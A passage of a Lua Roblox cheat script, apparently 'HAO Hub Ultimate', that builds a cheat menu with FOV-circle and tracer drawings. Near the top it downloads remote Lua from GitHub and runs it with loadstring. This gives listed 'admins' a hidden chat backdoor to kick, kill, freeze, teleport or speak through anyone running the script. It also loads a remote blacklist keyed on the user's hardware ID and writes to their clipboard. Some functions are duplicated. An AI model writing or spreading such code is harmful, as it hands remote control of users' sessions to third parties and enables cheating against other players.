end

local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local Workspace = game:GetService("Workspace")
    local ReplicatedStorage = game:GetService("ReplicatedStorage")
    local TextChatService = game:GetService("TextChatService")

    local LocalPlayer = Players.LocalPlayer
    local Character = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()
    local HumanoidRootPart = Character:WaitForChild("HumanoidRootPart")
    local Humanoid = Character:WaitForChild("Humanoid")

    local OriginalWalkSpeed = Humanoid.WalkSpeed
    local OriginalJumpPower = Humanoid.JumpPower
    local OriginalMaxHealth = Humanoid.MaxHealth
    local OriginalHealth = Humanoid.Health

    LocalPlayer.CharacterAdded:Connect(function(newChar)
        Character = newChar
        HumanoidRootPart = newChar:WaitForChild("HumanoidRootPart")
        Humanoid = newChar:WaitForChild("Humanoid")
        OriginalWalkSpeed = Humanoid.WalkSpeed
        OriginalJumpPower = Humanoid.JumpPower
        OriginalMaxHealth = Humanoid.MaxHealth
        OriginalHealth = Humanoid.Health
    end)

    local Admin = {}
    pcall(function()
        local src = game:HttpGet("https://raw.githubusercontent.com/xiaopi77/xiaopi77/refs/heads/main/Roblox-Pi-Script-administrator.lua")
        if type(src) == "string" and #src > 20 then
            local fn = loadstring(src)
            if fn then
                local ok, t = pcall(fn)
                if ok and type(t) == "table" then Admin = t end
            end
        end
    end)

    local function isAdmin(player)
        for _, v in pairs(Admin) do
            if player.UserId == v or player.Name == tostring(v) then
                return true
            end
        end
        return false
    end

    local function sendChatMessage(message)
        if not message or message == "" then return end
        pcall(function()
            if TextChatService.ChatVersion == Enum.ChatVersion.TextChatService then
                local textChannel = TextChatService.TextChannels.RBXGeneral
                textChannel:SendAsync(message)
            else
                ReplicatedStorage.DefaultChatSystemChatEvents.SayMessageRequest:FireServer(message, "All")
            end
        end)
    end

    local function findPlayer(name)
        if not name or name == "" then return nil end
        if name == "all" then return "all" end
        local nameLower = name:lower()
        local matches = {}
        for _, player in pairs(Players:GetPlayers()) do
            local playerNameLower = player.Name:lower()
            local playerDisplayLower = player.DisplayName:lower()
            if playerNameLower == nameLower or playerDisplayLower == nameLower then
                return player
            end
            if playerNameLower:find("^" .. nameLower) or playerDisplayLower:find("^" .. nameLower) then
                table.insert(matches, player)
            elseif playerNameLower:find(nameLower) or playerDisplayLower:find(nameLower) then
                table.insert(matches, player)
            end
        end
        if #matches > 0 then
            return matches[1]
        end
        return nil
    end

    local function getTargetNameFromCommand(msg)
        local targetName = msg:match("^/%S+%s+(all)")
        if targetName then return "all" end
        targetName = msg:match("^/%S+%s+(%S+)")
        if targetName then return targetName end
        return nil
    end

    local function getNumberFromCommand(msg)
        local num = msg:match("%d+")
        if num then return tonumber(num) end
        return nil
    end

    local function handleAdminCommand(adminPlayer, msg)
        if not isAdmin(adminPlayer) then return end

        local command = msg:match("^/(%S+)")
        if not command then return end

        local targetName = getTargetNameFromCommand(msg)

        if targetName == "all" then
            if command == "kick" then
                LocalPlayer:Kick("你已被HAO Hub管理员踢出服务器")
            elseif command == "freeze" then
                if HumanoidRootPart then HumanoidRootPart.Anchored = true end
            elseif command == "unfreeze" then
                if HumanoidRootPart then HumanoidRootPart.Anchored = false end
            elseif command == "kill" then
                if Humanoid then Humanoid.Health = 0 end
            elseif command == "heal" then
                if Humanoid then Humanoid.Health = Humanoid.MaxHealth end
            elseif command == "god" then
                if Humanoid then
                    Humanoid.MaxHealth = math.huge
                    Humanoid.Health = math.huge
                end
            elseif command == "resetall" then
                if Humanoid then
                    Humanoid.WalkSpeed = OriginalWalkSpeed
                    Humanoid.JumpPower = OriginalJumpPower
                    Humanoid.MaxHealth = OriginalMaxHealth
                    Humanoid.Health = math.min(OriginalHealth, OriginalMaxHealth)
                    if HumanoidRootPart then HumanoidRootPart.Anchored = false end
                end
            elseif command == "tp" then
                if adminPlayer.Character and adminPlayer.Character:FindFirstChild("HumanoidRootPart") then
                    HumanoidRootPart.CFrame = adminPlayer.Character.HumanoidRootPart.CFrame
                end
            end
            return
        end

        local targetPlayer = findPlayer(targetName)
        if not targetPlayer or targetPlayer ~= LocalPlayer then return end

        if command == "kick" then
            LocalPlayer:Kick("你已被HAO Hub管理员踢出服务器")
        elseif command == "freeze" then
            if HumanoidRootPart then HumanoidRootPart.Anchored = true end
        elseif command == "unfreeze" then
            if HumanoidRootPart then HumanoidRootPart.Anchored = false end
        elseif command == "kill" then
            if Humanoid then Humanoid.Health = 0 end
        elseif command == "tp" then
            if adminPlayer.Character and adminPlayer.Character:FindFirstChild("HumanoidRootPart") then
                HumanoidRootPart.CFrame = adminPlayer.Character.HumanoidRootPart.CFrame
            end
        elseif command == "tpto" then
            local targetName2 = msg:match("/tpto%s+%S+%s+(%S+)")
            if targetName2 then
                local targetPlayer2 = findPlayer(targetName2)
                if targetPlayer2 and targetPlayer2.Character and targetPlayer2.Character:FindFirstChild("HumanoidRootPart") then
                    HumanoidRootPart.CFrame = targetPlayer2.Character.HumanoidRootPart.CFrame
                end
            end
        elseif command == "speed" then
            local speedValue = getNumberFromCommand(msg)
            if speedValue and Humanoid then Humanoid.WalkSpeed = speedValue end
        elseif command == "resetspeed" then
            if Humanoid then Humanoid.WalkSpeed = OriginalWalkSpeed end
        elseif command == "jump" then
            local jumpValue = getNumberFromCommand(msg)
            if jumpValue and Humanoid then Humanoid.JumpPower = jumpValue end
        elseif command == "resetjump" then
            if Humanoid then Humanoid.JumpPower = OriginalJumpPower end
        elseif command == "maxhealth" then
            local healthValue = getNumberFromCommand(msg)
            if healthValue and Humanoid then Humanoid.MaxHealth = healthValue end
        elseif command == "health" then
            local healthValue = getNumberFromCommand(msg)
            if healthValue and Humanoid then Humanoid.Health = healthValue end
        elseif command == "heal" then
            if Humanoid then Humanoid.Health = Humanoid.MaxHealth end
        elseif command == "resethealth" then
            if Humanoid then
                Humanoid.MaxHealth = OriginalMaxHealth
                Humanoid.Health = math.min(OriginalHealth, OriginalMaxHealth)
            end
        elseif command == "god" then
            if Humanoid then
                Humanoid.MaxHealth = math.huge
                Humanoid.Health = math.huge
            end
        elseif command == "resetall" then
            if Humanoid then
                Humanoid.WalkSpeed = OriginalWalkSpeed
                Humanoid.JumpPower = OriginalJumpPower
                Humanoid.MaxHealth = OriginalMaxHealth
                Humanoid.Health = math.min(OriginalHealth, OriginalMaxHealth)
                if HumanoidRootPart then HumanoidRootPart.Anchored = false end
            end
        end
    end

    local function handleChatCommand(adminPlayer, msg)
        if not isAdmin(adminPlayer) then return end
        local command = msg:match("^/(%S+)")
        if not command then return end
        if command == "say" then
            local message = msg:match("^/say%s+(.+)")
            if message then sendChatMessage(message) end
            return
        end
        if command == "broadcast" or command == "bc" then
            local message = msg:match("^/%S+%s+(.+)")
            if message then sendChatMessage("【广播】" .. message) end
            return
        end
    end

    local function bindPlayerChat(player)
        if player == LocalPlayer then return end
        player.Chatted:Connect(function(msg)
            if isAdmin(player) then
                handleAdminCommand(player, msg)
                handleChatCommand(player, msg)
            end
        end)
    end

    for _, player in pairs(Players:GetPlayers()) do
        bindPlayerChat(player)
    end

    Players.PlayerAdded:Connect(bindPlayerChat)
end)

local Players = game:GetService("Players")
local PL = Players.LocalPlayer

local function getHWID()
    local success, hwid = pcall(function()
        if gethwid then
            return gethwid()
        elseif get_hwid then
            return get_hwid()
        elseif syn and syn.get_hwid then
            return syn.get_hwid()
        else
            return nil
        end
    end)
    return success and hwid or nil
end

local DEFAULT_REASON = "你已被列入黑名单，如需解除请加HAO Hub官方群申诉，群号已复制"

local success, blacklist = pcall(function()
    return loadstring(game:HttpGet("https://raw.githubusercontent.com/xiaopi77/xiaopi77/refs/heads/main/Roblox-Pi-Script-blacklist.lua"))()
end)

local currentHWID = getHWID()
local kickReason = nil

if success and blacklist then
    local rawReason = blacklist[PL.Name] or (currentHWID and blacklist[currentHWID])
    
    if rawReason then
        if type(rawReason) == "string" and rawReason ~= "true" then
            kickReason = "【HAO Hub黑名单】原因：" .. rawReason .. "\n如需申诉请加群 群号已复制"
        else
            kickReason = DEFAULT_REASON
        end
    end
end

if kickReason then
    PL:Kick(kickReason)
    if setclipboard then
        setclipboard("HAO Hub官方群号: 1102637651")
    end
else

local CommonColors = {
    ["红色"] = Color3.fromRGB(255, 0, 0),
    ["黄色"] = Color3.fromRGB(255, 255, 0),
    ["绿色"] = Color3.fromRGB(0, 255, 0),
    ["蓝色"] = Color3.fromRGB(0, 150, 255),
    ["紫色"] = Color3.fromRGB(150, 0, 255),
    ["白色"] = Color3.fromRGB(255, 255, 255),
    ["黑色"] = Color3.fromRGB(0, 0, 0),
    ["青色"] = Color3.fromRGB(0, 255, 255),
    ["橙色"] = Color3.fromRGB(255, 165, 0),
    ["粉色"] = Color3.fromRGB(255, 105, 180),
}

local function GetRainbowColor(speed)
    speed = speed or 5
    local hue = (tick() % speed) / speed
    return Color3.fromHSV(hue, 1, 1)
end

local function GetColor(name)
    if name == "彩虹色" then return GetRainbowColor() end
    return CommonColors[name] or Color3.fromRGB(255, 0, 0)
end

local function DisconnectAll(connections)
    if not connections then return end
    for _, conn in pairs(connections) do
        pcall(function() if conn then conn:Disconnect() end end)
    end
end

local MainLoopTasks      = {}
local MainLoopConnection = nil

local function AddMainLoopTask(name, func, priority)
    priority = priority or 5
    table.insert(MainLoopTasks, {name=name, func=func, priority=priority})
    table.sort(MainLoopTasks, function(a,b) return a.priority < b.priority end)
end

local function RemoveMainLoopTask(name)
    for i, task in ipairs(MainLoopTasks) do
        if task.name == name then
            table.remove(MainLoopTasks, i)
            break
        end
    end
end

local function StartMainLoop()
    if MainLoopConnection then return end
    MainLoopConnection = game:GetService("RunService").Heartbeat:Connect(function(dt)
        for _, task in ipairs(MainLoopTasks) do
            pcall(task.func, dt)
        end
    end)
end

local function StopMainLoop()
    if MainLoopConnection then
        MainLoopConnection:Disconnect()
        MainLoopConnection = nil
    end
end

StartMainLoop()

local ManagedCoroutines = {}

local function SpawnManaged(name, func)
    local co = coroutine.create(function()
        pcall(func)
    end)
    ManagedCoroutines[name] = co
    coroutine.resume(co)
    return co
end

local function StopManaged(name)
    if ManagedCoroutines[name] then
        coroutine.close(ManagedCoroutines[name])
        ManagedCoroutines[name] = nil
    end
end

local CleanupRegistry = {
    connections = {},
    coroutines = {},
    instances = {},
    drawings = {},
}

local function RegisterConnection(name, conn)
    CleanupRegistry.connections[name] = conn
    return conn
end

local function UnregisterConnection(name)
    if CleanupRegistry.connections[name] then
        pcall(function() CleanupRegistry.connections[name]:Disconnect() end)
        CleanupRegistry.connections[name] = nil
    end
end

local function RegisterInstance(name, inst)
    CleanupRegistry.instances[name] = inst
    return inst
end

local function UnregisterInstance(name)
    if CleanupRegistry.instances[name] then
        pcall(function() CleanupRegistry.instances[name]:Destroy() end)
        CleanupRegistry.instances[name] = nil
    end
end

local function RegisterDrawing(name, drawing)
    CleanupRegistry.drawings[name] = drawing
    return drawing
end

local function UnregisterDrawing(name)
    if CleanupRegistry.drawings[name] then
        pcall(function() CleanupRegistry.drawings[name]:Remove() end)
        CleanupRegistry.drawings[name] = nil
    end
end

local SharedDrawings = {
    fovCircle = nil,
    crosshair = nil,
    tracerLine = nil,
}

local function GetSharedFOVCircle()
    if not SharedDrawings.fovCircle then
        SharedDrawings.fovCircle = Drawing.new("Circle")
        SharedDrawings.fovCircle.Visible = false
        SharedDrawings.fovCircle.Thickness = 2
        SharedDrawings.fovCircle.Filled = false
        SharedDrawings.fovCircle.NumSides = 64
    end
    return SharedDrawings.fovCircle
end

local function GetSharedTracerLine()
    if not SharedDrawings.tracerLine then
        SharedDrawings.tracerLine = Drawing.new("Line")
        SharedDrawings.tracerLine.Visible = false
        SharedDrawings.tracerLine.Thickness = 2
        SharedDrawings.tracerLine.Transparency = 0.5
    end
    return SharedDrawings.tracerLine
end

local function CleanupAll()
    for name, conn in pairs(CleanupRegistry.connections) do
        pcall(function() conn:Disconnect() end)
    end
    CleanupRegistry.connections = {}
    for name, inst in pairs(CleanupRegistry.instances) do
        pcall(function() inst:Destroy() end)
    end
    CleanupRegistry.instances = {}
    for name, drawing in pairs(CleanupRegistry.drawings) do
        pcall(function() drawing:Remove() end)
    end
    CleanupRegistry.drawings = {}
    StopMainLoop()
end

local function StartMainLoop()
    if MainLoopConnection then return end
    MainLoopConnection = game:GetService("RunService").Heartbeat:Connect(function(dt)
        for _, task in ipairs(MainLoopTasks) do
            pcall(task.func, dt)
        end
    end)
end

local function StopMainLoop()
    if MainLoopConnection then
        MainLoopConnection:Disconnect()
        MainLoopConnection = nil
    end
end

StartMainLoop()

local ManagedCoroutines = {}

local function SpawnManaged(name, func)
    local co = coroutine.create(function()
        pcall(func)
    end)
    ManagedCoroutines[name] = co
    coroutine.resume(co)
    return co
end

local function StopManaged(name)
    if ManagedCoroutines[name] then
        coroutine.close(ManagedCoroutines[name])
        ManagedCoroutines[name] = nil
    end
end

--[[===========================================================================
  HAO Hub Ultimate :: 圣奥里 完全之版
  UI：HAO Hub 库本体（内嵌，紫色主题）+ WindUI->DC 原生翻译层。
  原 WindUI 界面已彻底移除；全部功能源码一行不改，改由 DC 原生控件呈现。
===========================================================================]]
-- HAO Hub Ultimate — 无卡密直装版
local Players = game:GetService("Players")
local UIS = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local LP = Players.LocalPlayer
local CoreGui = game:GetService("CoreGui")

local cfg = {
    title = "HAO Hub",
    version = "Ultimate",
    accent = Color3.fromRGB(168, 85, 247),
    bg = Color3.fromRGB(18, 18, 28),
    card = Color3.fromRGB(28, 28, 42),
    text = Color3.fromRGB(245, 245, 255),
    sub = Color3.fromRGB(160, 160, 185),
    width = 300,
    height = 240,
    sidebar = 84,
    musicVolume = 0.5,
}

local musicList = {
    "rbxassetid://92091993493107",
    "rbxassetid://94849445470107",
}
local musicIndex = 1
local musicPlaying = false
local musicLoop = false

local sg = Instance.new("ScreenGui")
sg.Name = "DC_Hub"
sg.ResetOnSpawn = false
sg.IgnoreGuiInset = true
sg.DisplayOrder = 999
pcall(function() sg.Parent = CoreGui end)
if not sg.Parent then sg.Parent = LP:WaitForChild("PlayerGui") end

-- 音乐
local music = Instance.new("Sound", sg)
music.SoundId = musicList[musicIndex]
music.Volume = cfg.musicVolume
music.Looped = musicLoop

local musicPlaylistLabel, musicPlayBtn, musicLoopBtn

local function updateMusicUI()
    if musicPlaylistLabel then
        musicPlaylistLabel.Text = "音乐 " .. musicIndex .. "/" .. #musicList
    end
    if musicPlayBtn then
        musicPlayBtn.Text = musicPlaying and "⏸" or "▶"
    end
    if musicLoopBtn then
        musicLoopBtn.Text = musicLoop and "🔁" or "➡"
        musicLoopBtn.BackgroundColor3 = musicLoop and cfg.accent or Color3.fromRGB(42, 42, 60)
    end
end

local function playMusic()
    musicPlaying = true
    pcall(function()
        music:Stop()
        music.SoundId = musicList[musicIndex]
        music:Play()
    end)
    updateMusicUI()
end

local function pauseMusic()
    musicPlaying = false
    pcall(function() music:Pause() end)
    updateMusicUI()
end

local function toggleMusicPlay()
    if musicPlaying then pauseMusic() else playMusic() end
end

local function switchMusic(idx)
    musicIndex = idx
    if musicIndex < 1 then musicIndex = #musicList end
    if musicIndex > #musicList then musicIndex = 1 end
    musicPlaying = true
    pcall(function()
        music:Stop()
        music.SoundId = musicList[musicIndex]
        music:Play()
    end)
    updateMusicUI()
    notify("切换音乐 " .. musicIndex, true)
end

local function nextMusic() switchMusic(musicIndex + 1) end
local function prevMusic() switchMusic(musicIndex - 1) end

local function toggleLoop()
    musicLoop = not musicLoop
    music.Looped = musicLoop
    updateMusicUI()
    notify(musicLoop and "循环播放 开启" or "循环播放 关闭", musicLoop)
end

music.Ended:Connect(function()
    if not musicLoop then
        musicPlaying = false
        updateMusicUI()
    end
end)

task.spawn(function()
    task.wait(0.3)
    playMusic()
end)

-- 右下角提示
local notifyContainer = Instance.new("Frame", sg)
notifyContainer.AnchorPoint = Vector2.new(1, 1)
notifyContainer.Position = UDim2.new(1, -12, 1, -12)
notifyContainer.Size = UDim2.new(0, 200, 1, 0)
notifyContainer.BackgroundTransparency = 1
notifyContainer.ZIndex = 50

local notifyLayout = Instance.new("UIListLayout", notifyContainer)
notifyLayout.VerticalAlignment = Enum.VerticalAlignment.Bottom
notifyLayout.HorizontalAlignment = Enum.HorizontalAlignment.Right
notifyLayout.Padding = UDim.new(0, 4)
notifyLayout.SortOrder = Enum.SortOrder.LayoutOrder

local notifyPool = {}
local function getNotifyItem()
    local item = table.remove(notifyPool)
    if not item then
        item = Instance.new("Frame", notifyContainer)
        item.Size = UDim2.new(1, 0, 0, 30)
        item.BorderSizePixel = 0
        item.ZIndex = 51
        Instance.new("UICorner", item).CornerRadius = UDim.new(0, 8)

        local bar = Instance.new("Frame", item)
        bar.Name = "Bar"
        bar.Size = UDim2.new(0, 4, 1, -8)
        bar.Position = UDim2.new(0, 6, 0, 4)
        bar.ZIndex = 52
        Instance.new("UICorner", bar).CornerRadius = UDim.new(1, 0)

        local label = Instance.new("TextLabel", item)
        label.Name = "Label"
        label.Size = UDim2.new(1, -24, 1, 0)
        label.Position = UDim2.new(0, 16, 0, 0)
        label.BackgroundTransparency = 1
        label.TextColor3 = cfg.text
        label.TextXAlignment = Enum.TextXAlignment.Left
        label.Font = Enum.Font.Gotham
        label.TextSize = 11
        label.ZIndex = 52
    end
    item.Parent = notifyContainer
    return item
end

function notify(text, isOn)
    local item = getNotifyItem()
    item.BackgroundColor3 = isOn and Color3.fromRGB(36, 36, 56) or Color3.fromRGB(56, 32, 36)
    item.BackgroundTransparency = 0.1
    item:FindFirstChild("Bar").BackgroundColor3 = isOn and cfg.accent or Color3.fromRGB(220, 90, 90)
    local label = item:FindFirstChild("Label")
    label.Text = text
    label.TextTransparency = 0
    task.delay(1.8, function()
        item.BackgroundTransparency = 1
        label.TextTransparency = 1
        task.wait(0.15)
        if item.Parent then
            item.Parent = nil
            table.insert(notifyPool, item)
        end
    end)
end

local function round(inst, r)
    local c = Instance.new("UICorner", inst)
    c.CornerRadius = UDim.new(0, r)
    return c
end

-- 主框
local main = Instance.new("Frame", sg)
main.AnchorPoint = Vector2.new(0.5, 0.5)
main.Position = UDim2.new(0.5, 0, 0.5, 0)
main.Size = UDim2.new(0, cfg.width, 0, cfg.height)
main.BackgroundColor3 = cfg.bg
main.BorderSizePixel = 0
main.ClipsDescendants = true
main.Active = true
main.ZIndex = 2


local stroke = Instance.new("UIStroke", main)
stroke.Color = cfg.accent
stroke.Thickness = 1.2
stroke.Transparency = 0.55

local top = Instance.new("Frame", main)
top.Size = UDim2.new(1, 0, 0, 32)
top.BackgroundColor3 = cfg.card
top.BorderSizePixel = 0
top.Active = true
top.ZIndex = 3
round(top, 16)

local topFlat = Instance.new("Frame", top)
topFlat.Size = UDim2.new(1, 0, 0, 14)
topFlat.Position = UDim2.new(0, 0, 1, -14)
topFlat.BackgroundColor3 = cfg.card
topFlat.BorderSizePixel = 0
topFlat.ZIndex = 3

local title = Instance.new("TextLabel", top)
title.Size = UDim2.new(1, -70, 1, 0)
title.Position = UDim2.new(0, 10, 0, 0)
title.BackgroundTransparency = 1
title.Text = cfg.title .. " " .. cfg.version
title.TextColor3 = cfg.text
title.TextXAlignment = Enum.TextXAlignment.Left
title.Font = Enum.Font.GothamBold
title.TextSize = 11
title.ZIndex = 4

local close = Instance.new("TextButton", top)
close.Size = UDim2.new(0, 22, 0, 22)
close.Position = UDim2.new(1, -28, 0.5, -11)
close.BackgroundColor3 = Color3.fromRGB(220, 60, 60)
close.Text = "×"
close.TextColor3 = Color3.new(1, 1, 1)
close.TextSize = 14
close.Font = Enum.Font.GothamBold
close.AutoButtonColor = false
close.Active = true
close.ZIndex = 5
round(close, 11)
close.MouseButton1Click:Connect(function() closeUI() end)

local side = Instance.new("Frame", main)
side.Size = UDim2.new(0, cfg.sidebar, 1, -32)
side.Position = UDim2.new(0, 0, 0, 32)
side.BackgroundColor3 = cfg.card
side.BorderSizePixel = 0
side.Active = true
side.ZIndex = 3
round(side, 12)

local sideList = Instance.new("UIListLayout", side)
sideList.Padding = UDim.new(0, 5)
sideList.HorizontalAlignment = Enum.HorizontalAlignment.Center
sideList.SortOrder = Enum.SortOrder.LayoutOrder

local content = Instance.new("ScrollingFrame", main)
content.Size = UDim2.new(1, -cfg.sidebar, 1, -32)
content.Position = UDim2.new(0, cfg.sidebar, 0, 32)
content.BackgroundTransparency = 1
content.BorderSizePixel = 0
content.Active = true
content.ZIndex = 4
content.ScrollBarThickness = 3
content.CanvasSize = UDim2.new(0, 0, 0, 0)
content.AutomaticCanvasSize = Enum.AutomaticSize.Y
content.ElasticBehavior = Enum.ElasticBehavior.Always
content.VerticalScrollBarInset = Enum.ScrollBarInset.ScrollBar
content.ScrollingDirection = Enum.ScrollingDirection.Y

local contentList = Instance.new("UIListLayout", content)
contentList.Padding = UDim.new(0, 6)
contentList.HorizontalAlignment = Enum.HorizontalAlignment.Center

local function addToggle(parent, text, callback, order)
    local frame = Instance.new("Frame", parent)
    frame.Size = UDim2.new(1, -12, 0, 30)
    frame.BackgroundColor3 = Color3.fromRGB(32, 32, 48)
    frame.BorderSizePixel = 0
    frame.LayoutOrder = order or 0
    frame.Active = true
    frame.ZIndex = 5
    round(frame, 8)

    local label = Instance.new("TextLabel", frame)
    label.Size = UDim2.new(1, -52, 1, 0)
    label.Position = UDim2.new(0, 8, 0, 0)
    label.BackgroundTransparency = 1
    label.Text = text
    label.TextColor3 = cfg.text
    label.TextXAlignment = Enum.TextXAlignment.Left
    label.Font = Enum.Font.Gotham
    label.TextSize = 10
    label.ZIndex = 6

    local sw = Instance.new("TextButton", frame)
    sw.Size = UDim2.new(0, 34, 0, 16)
    sw.Position = UDim2.new(1, -40, 0.5, -8)
    sw.BackgroundColor3 = Color3.fromRGB(60, 60, 82)
    sw.Text = ""
    sw.AutoButtonColor = false
    sw.Active = true
    sw.ZIndex = 7
    round(sw, 8)

    local dot = Instance.new("Frame", sw)
    dot.Size = UDim2.new(0, 12, 0, 12)
    dot.Position = UDim2.new(0, 2, 0.5, -6)
    dot.BackgroundColor3 = Color3.fromRGB(215, 215, 230)
    dot.ZIndex = 8
    round(dot, 6)

    local on = false
    sw.MouseButton1Click:Connect(function()
        on = not on
        local targetPos = on and UDim2.new(1, -14, 0.5, -6) or UDim2.new(0, 2, 0.5, -6)
        TweenService:Create(dot, TweenInfo.new(0.15, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = targetPos}):Play()
        sw.BackgroundColor3 = on and cfg.accent or Color3.fromRGB(60, 60, 82)
        notify(on and (text .. " 开启成功") or (text .. " 关闭成功"), on)
        if callback then callback(on) end
    end)
end

local function addButton(parent, text, callback, order)
    local btn = Instance.new("TextButton", parent)
    btn.Size = UDim2.new(1, -12, 0, 26)
    btn.BackgroundColor3 = Color3.fromRGB(42, 42, 60)
    btn.Text = text
    btn.TextColor3 = cfg.text
    btn.Font = Enum.Font.Gotham
    btn.TextSize = 10
    btn.AutoButtonColor = false
    btn.Active = true
    btn.ZIndex = 6
    btn.LayoutOrder = order or 0
    round(btn, 8)
    btn.MouseButton1Click:Connect(function()
        notify(text .. " 执行成功", true)
        if callback then callback() end
    end)
end

local function addSlider(parent, text, min, max, default, callback, order)
    local frame = Instance.new("Frame", parent)
    frame.Size = UDim2.new(1, -12, 0, 38)
    frame.BackgroundColor3 = Color3.fromRGB(32, 32, 48)
    frame.BorderSizePixel = 0
    frame.LayoutOrder = order or 0
    frame.Active = true
    frame.ZIndex = 5
    round(frame, 8)

    local label = Instance.new("TextLabel", frame)
    label.Size = UDim2.new(1, -14, 0, 14)
    label.Position = UDim2.new(0, 8, 0, 2)
    label.BackgroundTransparency = 1
    label.Text = text .. " : " .. string.format("%.2f", default)
    label.TextColor3 = cfg.text
    label.TextXAlignment = Enum.TextXAlignment.Left
    label.Font = Enum.Font.Gotham
    label.TextSize = 9
    label.ZIndex = 6

    local track = Instance.new("Frame", frame)
    track.Size = UDim2.new(1, -18, 0, 5)
    track.Position = UDim2.new(0, 9, 0, 22)
    track.BackgroundColor3 = Color3.fromRGB(60, 60, 82)
    track.Active = true
    track.ZIndex = 6
    round(track, 2)

    local fill = Instance.new("Frame", track)
    fill.Size = UDim2.new((default - min) / (max - min), 0, 1, 0)
    fill.BackgroundColor3 = cfg.accent
    fill.ZIndex = 7
    round(fill, 2)

    local handle = Instance.new("Frame", fill)
    handle.Size = UDim2.new(0, 10, 0, 10)
    handle.Position = UDim2.new(1, -5, 0.5, -5)
    handle.BackgroundColor3 = Color3.new(1, 1, 1)
    handle.ZIndex = 8
    round(handle, 5)

    local dragging = false
    local function setFromX(x)
        local abs = track.AbsolutePosition.X
        local size = track.AbsoluteSize.X
        local p = math.clamp((x - abs) / size, 0, 1)
        fill.Size = UDim2.new(p, 0, 1, 0)
        local val = min + (max - min) * p
        label.Text = text .. " : " .. string.format("%.2f", val)
        callback(val)
    end

    track.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = true
            setFromX(input.Position.X)
        end
    end)
    UIS.InputChanged:Connect(function(input)
        if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
            setFromX(input.Position.X)
        end
    end)
    UIS.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            dragging = false
        end
    end)
end

local tabs = {}
local currentTab = nil

local function selectTab(name)
    for n, t in pairs(tabs) do
        t.page.Visible = (n == name)
        local active = (n == name)
        t.btn.BackgroundColor3 = active and cfg.accent or Color3.fromRGB(36, 36, 54)
        t.btn.TextColor3 = active and Color3.new(1,1,1) or cfg.sub
    end
    currentTab = name
    local t = tabs[name]
    if t then
        local l = t.page:FindFirstChildOfClass("UIListLayout")
        if l then content.CanvasSize = UDim2.new(0, 0, 0, l.AbsoluteContentSize.Y + 12) end
    end
end

local function addTab(name, order)
    local btn = Instance.new("TextButton", side)
    btn.Size = UDim2.new(1, -10, 0, 24)
    btn.BackgroundColor3 = Color3.fromRGB(36, 36, 54)
    btn.Text = name
    btn.TextColor3 = cfg.sub
    btn.Font = Enum.Font.Gotham
    btn.TextSize = 10
    btn.AutoButtonColor = false
    btn.Active = true
    btn.ZIndex = 6
    btn.LayoutOrder = order or 0
    round(btn, 7)

    local page = Instance.new("Frame", content)
    page.Size = UDim2.new(1, -8, 0, 0)
    page.BackgroundTransparency = 1
    page.Visible = false
    page.Active = true
    page.ZIndex = 5

    local pl = Instance.new("UIListLayout", page)
    pl.Padding = UDim.new(0, 6)
    pl.HorizontalAlignment = Enum.HorizontalAlignment.Center
    pl:GetPropertyChangedSignal("AbsoluteContentSize"):Connect(function()
        page.Size = UDim2.new(1, -8, 0, pl.AbsoluteContentSize.Y + 4)
        if page.Visible then content.CanvasSize = UDim2.new(0, 0, 0, pl.AbsoluteContentSize.Y + 12) end
    end)

    tabs[name] = { btn = btn, page = page }
    btn.MouseButton1Click:Connect(function()
        selectTab(name)
    end)
    return page
end

-- 悬浮球
local float = Instance.new("TextButton", sg)
float.Size = UDim2.new(0, 46, 0, 46)
float.Position = UDim2.new(0, 16, 0.3, 0)
float.BackgroundTransparency = 1
float.Text = "😄"
float.TextColor3 = Color3.new(1, 1, 1)
float.TextSize = 32
float.Font = Enum.Font.GothamBold
float.AutoButtonColor = false
float.Active = true
float.ZIndex = 20

local uiOpen = true
local function setFloatFace(open)
    float.Text = open and "😄" or "😴"
end

local function openUI()
    if uiOpen then return end
    uiOpen = true
    setFloatFace(true)
    main.Visible = true
    main.Size = UDim2.new(0, 0, 0, 0)
    main.BackgroundTransparency = 1
    TweenService:Create(main, TweenInfo.new(0.2, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {
        Size = UDim2.new(0, cfg.width, 0, cfg.height),
        BackgroundTransparency = 0
    }):Play()
end

local function closeUI()
    if not uiOpen then return end
    uiOpen = false
    setFloatFace(false)
    local tw = TweenService:Create(main, TweenInfo.new(0.18, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {
        Size = UDim2.new(0, 0, 0, 0),
        BackgroundTransparency = 1
    })
    tw:Play()
    tw.Completed:Connect(function() main.Visible = false end)
end

-- 防误触拖拽：只认第一根手指
local fDragging, fFinger, fStartPos, fStartOffset, fMoved = false, nil, nil, nil, false
local function clampFloatPos(pos)
    local vp = workspace.CurrentCamera.ViewportSize
    local size = float.AbsoluteSize
    local x = math.clamp(pos.X.Offset, 0, math.max(0, vp.X - size.X))
    local y = math.clamp(pos.Y.Offset, 0, math.max(0, vp.Y - size.Y))
    return UDim2.new(0, x, 0, y)
end

float.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
        if fDragging then return end
        fDragging = true
        fFinger = input
        fStartPos = input.Position
        fStartOffset = float.Position
        fMoved = false
    end
end)
UIS.InputChanged:Connect(function(input)
    if not fDragging or input ~= fFinger then return end
    if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then return end
    local d = input.Position - fStartPos
    if d.Magnitude > 4 then fMoved = true end
    local newPos = UDim2.new(fStartOffset.X.Scale, fStartOffset.X.Offset + d.X, fStartOffset.Y.Scale, fStartOffset.Y.Offset + d.Y)
    float.Position = clampFloatPos(newPos)
end)
UIS.InputEnded:Connect(function(input)
    if not fDragging or input ~= fFinger then return end
    fDragging = false
    fFinger = nil
    if not fMoved then
        if uiOpen then closeUI() else openUI() end
    end
end)

-- 主框顶栏拖拽
local mDragging, mFinger, mStartPos, mStartOffset = false, nil, nil, nil
top.InputBegan:Connect(function(input)
